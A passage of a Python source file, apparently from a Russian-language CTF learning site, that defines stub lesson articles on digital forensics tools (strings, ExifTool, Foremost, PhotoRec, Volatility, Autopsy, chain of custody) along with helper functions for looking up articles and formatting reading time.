Скачай CTF-файл.
"""
    },
    "forensics_strings": {
        "id": "forensics_strings",
        "category": "forensics",
        "title": "Strings",
        "short_description": "Строки в файлах",
        "reading_time": 4,
        "difficulty": "Легко",
        "content": """
# Strings

    strings file.bin

## Практика

Скачай CTF-файл.
"""
    },
    "forensics_exiftool": {
        "id": "forensics_exiftool",
        "category": "forensics",
        "title": "ExifTool",
        "short_description": "Метаданные",
        "reading_time": 5,
        "difficulty": "Легко",
        "content": """
# ExifTool

    exiftool image.jpg

## Практика

Скачай CTF-файл.
"""
    },
    "forensics_carving": {
        "id": "forensics_carving",
        "category": "forensics",
        "title": "File Carving",
        "short_description": "Восстановление файлов",
        "reading_time": 7,
        "difficulty": "Сложно",
        "content": """
# File Carving

    foremost file.img
    photorec file.img

## Практика

Скачай CTF-файл.
"""
    },
    "forensics_memory": {
        "id": "forensics_memory",
        "category": "forensics",
        "title": "Анализ памяти",
        "short_description": "Volatility",
        "reading_time": 8,
        "difficulty": "Сложно",
        "content": """
# Анализ памяти

    volatility -f memory.dmp imageinfo

## Практика

Скачай CTF-файл.
"""
    },
    "forensics_disk": {
        "id": "forensics_disk",
        "category": "forensics",
        "title": "Анализ дисков",
        "short_description": "Autopsy",
        "reading_time": 6,
        "difficulty": "Сложно",
        "content": """
# Анализ дисков

Autopsy — инструмент для анализа дисков.

## Практика

Скачай CTF-файл.
"""
    },
    "forensics_tools": {
        "id": "forensics_tools",
        "category": "forensics",
        "title": "Инструменты форензики",
        "short_description": "Обзор инструментов",
        "reading_time": 6,
        "difficulty": "Легко",
        "content": """
# Инструменты

- Autopsy — анализ дисков
- Volatility — память
- Foremost — восстановление
- PhotoRec — файлы

## Практика

Скачай CTF-файл.
"""
    },
    "forensics_chain": {
        "id": "forensics_chain",
        "category": "forensics",
        "title": "Chain of Custody",
        "short_description": "Цепочка доказательств",
        "reading_time": 5,
        "difficulty": "Легко",
        "content": """
# Chain of Custody

Документирование всех действий с доказательствами.

## Практика

Скачай CTF-файл.
"""
    }
}


def get_all_categories():
    return LEARNING_CATEGORIES


def get_category(category_id):
    for cat in LEARNING_CATEGORIES:
        if cat["id"] == category_id:
            return cat
    return None


def get_articles_by_category(category_id):
    articles = []
    for article in ARTICLES.values():
        if article["category"] == category_id:
            articles.append(article)
    return articles


def get_article(article_id):
    return ARTICLES.get(article_id)


def get_reading_time_text(minutes):
    if minutes == 1:
        return "1 минута"
    elif 2 <= minutes <= 4:
        return f"{minutes} минуты"
    else:
        return f"{minutes} минут"